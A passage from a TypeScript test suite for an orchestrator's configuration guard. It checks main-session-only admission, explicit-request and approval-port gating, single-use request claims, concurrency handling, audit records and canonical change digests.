    'POST nowhere', {})).toThrow(/no attribution/)
  store.close()
})

/**
 * The tool guard on its own: the main Session, an explicit request the gate admitted and handed to it in its open turn, the one
 * claim on that request, and the approval port that decides the exact change. The store answers with one Trigger and one Decision,
 * and the ledgers are real ones over an in-memory store, so each check is exercised without a running instance.
 */
interface Ledgers { requests: RequestLedger; consumption: ConsumptionLedger }
/** The two ledgers a tool guard reads, over one store: a case may pre-claim an entry or read it back. */
const openLedgers = (): Ledgers => {
  const values = new Map<string, unknown>()
  const kv = { get: (key: string) => values.get(key) as never, set: (key: string, value: unknown) => { values.set(key, value) },
    delete: (key: string) => { values.delete(key) }, atomic: <T>(run: () => T): T => run() }
  return { requests: new RequestLedger(kv), consumption: new ConsumptionLedger({ store: kv, now: () => '2026-12-23T00:00:00.000Z' }) }
}
function toolGuard(options: { master?: string; trigger?: Record<string, unknown> | undefined; decision?: Record<string, unknown> | undefined
  dispositions?: (id: string) => { decisionId?: string } | undefined
  audit?: { record: (actor: unknown, entry: unknown) => unknown; durable: (actor: unknown, entry: unknown) => unknown }
  current?: Record<string, unknown>
  /** What the delivered-request ledger holds for `t1`: its message id, or `null` for a Trigger it never delivered. */
  delivered?: string | null
  /** The messages the main Session's open turn took; the default is the delivered one. */
  turn?: readonly string[]
  /** The approval port; `null` composes none, which is this slice's shipped state, and the default allows the change. */
  approval?: ApprovalPort | null
  ledgers?: Ledgers } = {}) {
  const recorded: { entry: Record<string, unknown>; durable: boolean }[] = []
  const audit = options.audit ?? {
    record: (_actor: unknown, entry: unknown) => { recorded.push({ entry: entry as Record<string, unknown>, durable: false }) },
    durable: (_actor: unknown, entry: unknown) => { recorded.push({ entry: entry as Record<string, unknown>, durable: true }) },
  }
  const found = options.trigger && !('absent' in options.trigger) ? options.trigger
    : { id: 't1', human: true, threads: [{ source: 'feishu', id: 'oc:om' }], actor: { source: 'feishu', id: 'ou_alice' } }
  const trigger = 'absent' in (options.trigger ?? {}) ? undefined : found
  const store = {
    triggers: { get: (id: string) => id === 't1' ? trigger as never : id === 't9' ? (options.trigger as never) : undefined,
      disposition: (id: string) => options.dispositions !== undefined ? options.dispositions(id) : id === 't1' ? { decisionId: 'd1' } : undefined },
    // A Decision the store does not hold answers nothing, so a case can record one that was lost.
    decisions: { get: (id: string) => options.decision !== undefined && 'absent' in options.decision ? undefined
      : id === 'd1' ? (options.decision ?? { kind: 'accept', strength: 'explicit', triggerIds: ['t1'] }) as never : undefined },
  }
  const ledgers = options.ledgers ?? openLedgers()
  const delivered = options.delivered === undefined ? DELIVERED : options.delivered
  if (delivered !== null && ledgers.requests.delivered('t1') === undefined) {
    ledgers.requests.record('t1', { messageId: delivered, evalId: 'e1', at: '2026-12-23T00:00:00.000Z' })
  }
  const asked: { trigger: string; digest: string; block: string }[] = []
  const port = options.approval === null ? undefined : options.approval ?? { request: async ({ trigger, change }: ApprovalRequest) => {
    asked.push({ trigger: trigger.id, digest: change.digest, block: change.descriptor.block })
    return 'allowed' as const
  } }
  const guard = new ConfigurationGuard({ store, masterId: options.master ?? 'master', audit,
    requests: { deliveredMessage: id => ledgers.requests.messageOf(id), openTurnInput: () => new Set(options.turn ?? [delivered ?? '']) },
    consumption: ledgers.consumption, ...port === undefined ? {} : { approval: () => port },
    // The settings a call is compared against; a case that saves no executor block needs none of them.
    current: () => (options.current ?? {}) as never })
  // A refused call is answered by its error; an admitted one answers the admission.
  const refused = async (run: () => Promise<unknown>): Promise<ConfigurationRefusal | undefined> => {
    try { await run(); return undefined } catch (error) {
      if (!(error instanceof ConfigurationRefusal)) throw error
      return error
    }
  }
  const call = (extra: Parameters<typeof request>[0] = {}) => { const asked = request(extra)
    return guard.admit({ agent: master, tool: 'orchestrator_settings_save' }, { ...asked.triggerId === undefined ? {} : { triggerId: asked.triggerId },
      change: describeOf(asked) }) }
  return { guard, recorded, refused, asked, ledgers, call }
}
const DELIVERED = String(messageId('candidate:e1'))
const master = { id: 'master' }
/** A guarded call citing `t1`; `extra` replaces any field, and an overriding `null` omits it. */
const request = (extra: { triggerId?: string | null; block?: string; digest?: string; revision?: number } = {}) =>
  Object.fromEntries(Object.entries({ triggerId: 't1', block: 'policy', digest: 'a', revision: 1, ...extra })
    .filter(([, value]) => value !== undefined && value !== null)) as { triggerId?: string; block: string; digest: string; revision: number }
/** The descriptor a `request` asks for: one block, one revision, and a value its digest stands for. */
const describeOf = (call: { block: string; digest: string; revision: number }) => (): ChangeDescriptor =>
  ({ v: 1, kind: call.block === 'prompts' ? 'prompts' : 'settings', block: call.block, baseRevision: call.revision, value: { digest: call.digest } })

it('admits a guarded save only in the main Session, and refuses a Worker, a subagent or a reviewer Session by identity', async () => {
  const { guard, refused } = toolGuard()
  for (const agent of [{ id: 'worker-ticket-1' }, { id: 'child-1' }, { id: 'reviewer-ticket-1' }, { id: 'orchestrator-elsewhere' }]) {
    const error = await refused(() => guard.admit({ agent, tool: 'orchestrator_settings_save' }, { triggerId: 't1', change: describeOf(request()) }))
    expect(error?.code).toBe('main-session-only')
    expect(error?.message).toContain('runs only in the main Session')
  }
  // An admitted save asks for the exact change and claims it once, recorded with the outcome and the digest.
  const admitted = await guard.admit({ agent: master, tool: 'orchestrator_settings_save' }, { triggerId: 't1', change: describeOf(request()) })
  expect(admitted.authorization).toMatchObject({ principal: 'main-session', scope: 'main-session', trigger: 't1',
    thread: 'feishu:oc:om', sender: 'feishu:ou_alice', approvalOutcome: 'allowed' })
  expect(admitted.authorization.changeDigest).toBe(admitted.change.digest)
  expect(admitted.claim.entry).toMatchObject({ state: 'pending', path: 'orchestrator_settings_save', target: 'policy' })
})

it('refuses a Trigger whose disposition names no Decision, and one whose batch does not hold it', async () => {
  const cases = [{ trigger: { human: false, threads: [] }, detail: 'bot' },
    { trigger: {}, decision: { kind: 'ignore', strength: 'inferred', triggerIds: ['t1'] }, detail: 'inferred' }]
  for (const item of cases) {
    const instance = toolGuard({ trigger: item.trigger, decision: item.decision as never })
    const error = await instance.refused(() => instance.call())
    expect(error?.code, item.detail).toBe('explicit-request')
  }
  // A disposition naming a Decision the store cannot find is no authority either.
  const lost = toolGuard({ trigger: {}, decision: { absent: true } as never })
  expect((await lost.refused(() => lost.call()))?.code).toBe('explicit-request')
  // A Trigger with no disposition at all reached no Decision, so it is no explicit request.
  const none = toolGuard({ dispositions: () => undefined })
  expect((await none.refused(() => none.call()))?.code).toBe('explicit-request')
})

it('admits a save only while its request is the open turn\'s, and marks one from an earlier turn stale', async () => {
  const missing = toolGuard({ delivered: null })
  expect((await missing.refused(() => missing.call()))?.code).toBe('stale-request')
  expect(missing.ledgers.consumption.entry('t1')).toBeUndefined()
  // A delivered Trigger whose card arrived in an earlier turn — the open turn took another message — is stale too.
  const earlier = toolGuard({ turn: [String(messageId('candidate:e0'))] })
  const stale = await earlier.refused(() => earlier.call())
  expect(stale?.code).toBe('stale-request')
  expect(stale?.message).toContain('open turn')
  // An older in-turn card stays usable beside a newer one delivered in the same turn, and one delivered in a later turn
  // leaves the still-open earlier card current.
  const both = toolGuard({ turn: [DELIVERED, String(messageId('candidate:e2'))] })
  expect(await both.refused(() => both.call())).toBeUndefined()
})

it('makes the absence of an approval port the refusal of every tool-origin save, before anything is written', async () => {
  const uncomposed = toolGuard({ approval: null })
  const error = await uncomposed.refused(() => uncomposed.call())
  expect(error?.code).toBe('approval-unavailable')
  expect(error?.message).toContain('composes no approval port')
  expect(uncomposed.ledgers.consumption.entry('t1')).toBeUndefined()
  expect(uncomposed.asked).toEqual([])
})

it('refuses a change the approval does not allow, and fails closed on an answer it cannot take', async () => {
  for (const [outcome, code] of [['refused', 'approval-denied'], ['absent', 'approval-unavailable'], ['garbage', 'approval-unavailable']] as const) {
    const instance = toolGuard({ approval: { request: async () => outcome as never } })
    expect((await instance.refused(() => instance.call()))?.code, outcome).toBe(code)
    expect(instance.ledgers.consumption.entry('t1')).toBeUndefined()
  }
  // A port that throws is no answer either, and an ask that fails writes nothing.
  const broken = toolGuard({ approval: { request: async () => { throw new Error('no turn is open') } } })
  expect((await broken.refused(() => broken.call()))?.code).toBe('approval-unavailable')
  expect(broken.ledgers.consumption.entry('t1')).toBeUndefined()
})

it('records the actual approval outcome when a port refuses, has no answer, or fails', async () => {
  const trigger = { id: 't1', human: true, threads: [{ source: 'feishu', id: 'oc:om' }], actor: { source: 'feishu', id: 'ou_alice' } } as unknown as Trigger
  const cases = [
    { request: async () => 'refused' as const, code: 'approval-denied', outcome: 'refused' },
    { request: async () => 'absent' as const, code: 'approval-unavailable', outcome: 'absent' },
    { request: async () => { throw new Error('no answerer') }, code: 'approval-unavailable', outcome: 'unavailable' },
  ]
  for (const item of cases) {
    const instance = toolGuard({ approval: { request: item.request } })
    const error = await instance.refused(() => instance.call())
    expect(error?.code, item.outcome).toBe(item.code)
    const descriptor = describeOf(request())()
    instance.guard.refuse({ agent: master, tool: 'orchestrator_settings_save' }, error, { trigger,
      change: { descriptor, digest: changeDigest(descriptor) } })
    expect(instance.recorded.at(-1)?.entry.authorization, item.outcome).toMatchObject({ approvalOutcome: item.outcome })
  }
})

it('asks the port for the exact change, and claims a request once: a second save on it is refused', async () => {
  const instance = toolGuard()
  const admitted = await instance.call()
  expect(instance.asked).toEqual([{ trigger: 't1', digest: admitted.change.digest, block: 'policy' }])
  // A second attempt, even a different change under the same Trigger, is refused: the request spends one change.
  // A different change under the same claim is that claim still in flight, and it never overwrites the winner's entry.
  expect((await instance.refused(() => instance.call({ digest: 'b' })))?.code).toBe('approval-in-flight')
  expect(instance.ledgers.consumption.entry('t1')?.changeDigest).toBe(admitted.change.digest)
  // The winner's entry becomes durable when the save is confirmed, and the request stays spent.
  expect(instance.guard.confirm(admitted)).toBe(true)
  expect(instance.ledgers.consumption.entry('t1')).toMatchObject({ state: 'confirmed', changeDigest: admitted.change.digest })
  expect((await instance.refused(() => instance.call()))?.code).toBe('request-consumed')
})

it('lets exactly one of two concurrent different-digest claims win, with one approval and no second change', async () => {
  const { guard, refused, asked, ledgers } = toolGuard()
  const first = guard.admit({ agent: master, tool: 'orchestrator_settings_save' }, { triggerId: 't1', change: describeOf(request({ digest: 'a' })) })
  const second = guard.admit({ agent: master, tool: 'orchestrator_settings_save' }, { triggerId: 't1', change: describeOf(request({ digest: 'b' })) })
  const settled = await Promise.allSettled([first, second])
  const won = settled.filter(item => item.status === 'fulfilled'), lost = settled.filter(item => item.status === 'rejected')
  expect(won).toHaveLength(1)
  expect(lost).toHaveLength(1)
  expect((lost[0] as PromiseRejectedResult).reason.code).toBe('approval-in-flight')
  expect(asked).toHaveLength(1)
  expect(ledgers.consumption.entry('t1')?.changeDigest).toBe((won[0] as PromiseFulfilledResult<Admission>).value.change.digest)
  // The winning claim is still pending, so the request is in flight for both until a confirm.
  expect((await refused(() => guard.admit({ agent: master, tool: 'orchestrator_settings_save' }, { triggerId: 't1', change: describeOf(request()) })))?.code)
    .toBe('approval-in-flight')
})

it('serializes an approval across two guard instances sharing the durable claim', async () => {
  const ledgers = openLedgers()
  const asked = vi.fn(async () => 'allowed' as const)
  const first = toolGuard({ ledgers, approval: { request: asked } })
  const second = toolGuard({ ledgers, approval: { request: asked } })
  await first.call()
  // The pending claim is written before the approval ask, so the second process never reaches its port.
  expect((await second.refused(() => second.call()))?.code).toBe('approval-in-flight')
  expect(asked).toHaveBeenCalledOnce()
  expect(ledgers.consumption.entry('t1')?.state).toBe('pending')
})

it('refuses an approval-stale change and releases the claim, while an ambiguous failure leaves it pending and spent', async () => {
  const instance = toolGuard()
  const admitted = await instance.call()
  const stale = await instance.refused(async () => instance.guard.revalidate(admitted, 'orchestrator_settings_save', describeOf(request({ revision: 2 }))()))
  expect(stale?.code).toBe('approval-stale')
  expect(stale?.message).toContain('nothing was saved')
  // A moved revision is a known pre-commit refusal: its claim is released, and the request may be made again with a new approval.
  expect(instance.ledgers.consumption.entry('t1')).toBeUndefined()
  expect(await instance.refused(() => instance.call({ revision: 2 }))).toBeUndefined()
  // An ambiguous failure — the save failed and nobody said it wrote nothing — keeps the claim pending, which refuses every later
  // save and cannot be cleared by a tool.
  const ambiguous = toolGuard()
  const claimed = await ambiguous.call()
  expect(claimed.claim.entry.state).toBe('pending')
  expect((await ambiguous.refused(() => ambiguous.call()))?.code).toBe('approval-in-flight')
  // A pending entry for another change is that change's approval still in flight.
  const inflight = toolGuard()
  inflight.ledgers.consumption.claim('t1', { changeDigest: 'x', path: 'orchestrator_settings_save', target: 'policy' })
  expect((await inflight.refused(() => inflight.call({ digest: 'y' })))?.code).toBe('approval-in-flight')
})

it('refuses a value the save would not take before an approval or a claim, and a path the inventory does not guard', async () => {
  const { guard, refused, asked, ledgers } = toolGuard()
  const invalid = await refused(() => guard.admit({ agent: master, tool: 'orchestrator_settings_save' },
    { triggerId: 't1', change: () => { throw new Error('paused must be a boolean') } }))
  expect(invalid?.code).toBe('invalid-change')
  expect(asked).toEqual([])
  expect(ledgers.consumption.entry('t1')).toBeUndefined()
  expect((await refused(() => guard.admit({ agent: master, tool: 'orchestrator_ticket_retry' },
    { triggerId: 't1', change: describeOf(request()) })))?.code).toBe('unknown-path')
  expect((await refused(() => guard.admit({ agent: master, tool: 'orchestrator_settings_save' },
    { change: describeOf(request()) })))?.code).toBe('explicit-request')
})

it('records a refusal with the Trigger, the change digest and the approval outcome, and no reason text or secret', async () => {
  const { guard, recorded, call, refused } = toolGuard({ approval: null })
  const error = await refused(() => call())
  const trigger = { id: 't1', human: true, threads: [{ source: 'feishu', id: 'oc:om' }], actor: { source: 'feishu', id: 'ou_alice' },
    source: 'feishu', at: '2026-12-23T00:00:00.000Z', text: '@bot save it', meta: {} } as unknown as Trigger
  const descriptor = describeOf(request())()
  guard.refuse({ agent: master, tool: 'orchestrator_settings_save' }, error, { trigger, change: { descriptor, digest: changeDigest(descriptor) } })
  const entry = recorded.at(-1)!.entry
  expect(entry).toMatchObject({ result: 'refused', path: 'orchestrator_settings_save',
    authorization: { principal: 'main-session', trigger: 't1', thread: 'feishu:oc:om', sender: 'feishu:ou_alice',
      approvalOutcome: 'absent', changeDigest: changeDigest(descriptor) } })
  // The record holds the refusal and the digests only: no approval id, no reason text and no connector secret (§8).
  expect(JSON.stringify(entry)).not.toMatch(/approvalId|reason|secret/)
})

/**
 * The change descriptor and its digest (design §4): the same value parses to the same descriptor whatever its key order, its
 * block and revision are part of the digest, and a value the save would refuse is refused before anything is claimed.
 */
describe('the canonical change descriptor', () => {
  /** The settings service's own parsers, over a store that answers each block's revision. */
  const host = (revisions: Record<string, number> = {}) => {
    const values = new Map(Object.entries(revisions))
    return {
      revisions: { blockRevision: (block: string) => values.get(block) ?? 0 },
      sources: {
        kind: (id: string) => id === 'github' || id === 'feishu' ? { kind: id } : undefined,
        validate: (id: string, value: { enabled: boolean; config: unknown }) => ({ id, ...value }),
        validatePolicy: (parts: Record<string, { allowed?: unknown[] }>) => Object.fromEntries(Object.entries(parts).map(([id, part]) =>
          [id, { ...part, allowed: part.allowed ?? [] }])),
      },
    }
  }
  it('digests one descriptor for semantically equal values, and a different one for another value or revision', () => {
    const value = { rules: [{ id: 'copy', name: 'Copy', instruction: 'Copy the PR.', enabled: true }], sources: { github: { allowed: [{ id: 'alice' }] } } }
    const reordered = { sources: { github: { allowed: [{ id: 'alice' }] } }, rules: [{ enabled: true, instruction: 'Copy the PR.', name: 'Copy', id: 'copy' }] }
    const first = describeSettingsChange(host({ policy: 4 }), 'policy', value)
    const second = describeSettingsChange(host({ policy: 4 }), 'policy', reordered)
    expect(first).toEqual(second)
    expect(changeDigest(first)).toBe(changeDigest(second))
    expect(first).toMatchObject({ v: 1, kind: 'settings', block: 'policy', baseRevision: 4 })
    // The block revision, the block and a changed value are each part of the digest.
    expect(changeDigest(describeSettingsChange(host({ policy: 5 }), 'policy', value))).not.toBe(changeDigest(first))
    expect(changeDigest(describeSettingsChange(host({ policy: 4 }), 'policy', { ...value, rules: [] }))).not.toBe(changeDigest(first))
    const other = describeSettingsChange(host({ policy: 4, eval: 4 }), 'eval', { mode: 'auto' })
    expect(changeDigest(other)).not.toBe(changeDigest(first))
  })
  it('parses a Source block and a prompt configuration with the schemas their saves use', () => {
    const source = describeSettingsChange(host({ 'source:github': 2 }), 'source:github', { enabled: true, config: { repository: 'acme/widgets' } })
    expect(source).toMatchObject({ kind: 'settings', block: 'source:github', source: 'github', baseRevision: 2 })
    // A Source the instance does not run, and a Source block that is not one, are refused.
    expect(() => describeSettingsChange(host(), 'source:gitlab', { enabled: true, config: {} })).toThrow(ChangeRefusal)
    expect(() => describeSettingsChange(host(), 'source:github', { enabled: 'yes', config: {} })).toThrow()
    // The pause block takes only the flag, and a settings block outside the tool's table is refused.
    expect(describeSettingsChange(host({ pause: 1 }), 'pause', { paused: true })).toMatchObject({ block: 'pause', value: { paused: true } })
    expect(() => describeSettingsChange(host(), 'pause', { paused: 'yes' })).toThrow()
    expect(() => describeSettingsChange(host(), 'deployment', {})).toThrow(ChangeRefusal)
    // A prompt configuration is the whole normalized value against the revision it edits, as the prompts save validates it.
    const config = { communication: 'c', scope: 's', delivery: 'd', skills: { review: 'text' } }
    const prompts = describePromptsChange({ currentRevision: () => 7, validate: value => ({ ...(value as typeof config), overrides: {} }) }, config)
    expect(prompts).toEqual({ v: 1, kind: 'prompts', block: 'prompts', baseRevision: 7, value: { ...config, overrides: {} } })
    expect(() => describePromptsChange({ currentRevision: () => 7, validate: () => { throw new Error('unknown built-in prompt part') } }, config))
      .toThrow('unknown built-in prompt part')
  })
  it('canonicalizes keys recursively, keeps array order and drops undefined members', () => {
    expect(canonicalJson({ b: 1, a: [{ d: undefined, c: 2 }] })).toEqual({ a: [{ c: 2 }], b: 1 })
    expect(canonicalDigest([1, 2])).not.toBe(canonicalDigest([2, 1]))
    expect(canonicalDigest({ a: 1, b: 2 })).toBe(canonicalDigest({ b: 2, a: 1 }))
    expect(canonicalDigest({ a: 1 })).toMatch(/^[0-9a-f]{64}$/)
  })
})

it('records an applied save durably with the digests of the configuration around it', async () => {
  const { guard, recorded, call } = toolGuard()
  const admitted = await call()
  const path = mutationPath('orchestrator_settings_save')!
  expect(guard.commit(path, 'orchestrator_settings_save', 'policy', { rules: [] }, { rules: [{ id: 'copy' }] }, admitted.actor,
    admitted.authorization)).toBe(true)
  expect(recorded.at(-1)).toEqual({ durable: true, entry: expect.objectContaining({ action: 'mutation', actor: 'main-session:t1',
    result: 'applied', target: { kind: 'settings', id: 'policy via orchestrator_settings_save' },
    previousDigest: configurationDigest({ rules: [] }), newDigest: configurationDigest({ rules: [{ id: 'copy' }] }), credential: 'main-session',
    scope: 'settings:write', authorization: expect.objectContaining({ approvalOutcome: 'allowed', changeDigest: admitted.change.digest }) }) })
  // A trail that cannot hold the record answers false, and the caller states that the change stands and its record does not.
  const failing = toolGuard({ audit: { record: () => {}, durable: () => { throw new Error('disk') } } })
  const second = await failing.call()
  expect(failing.guard.commit(path, 'orchestrator_settings_save', 'policy', {}, {}, second.actor, second.authorization)).toBe(false)
})
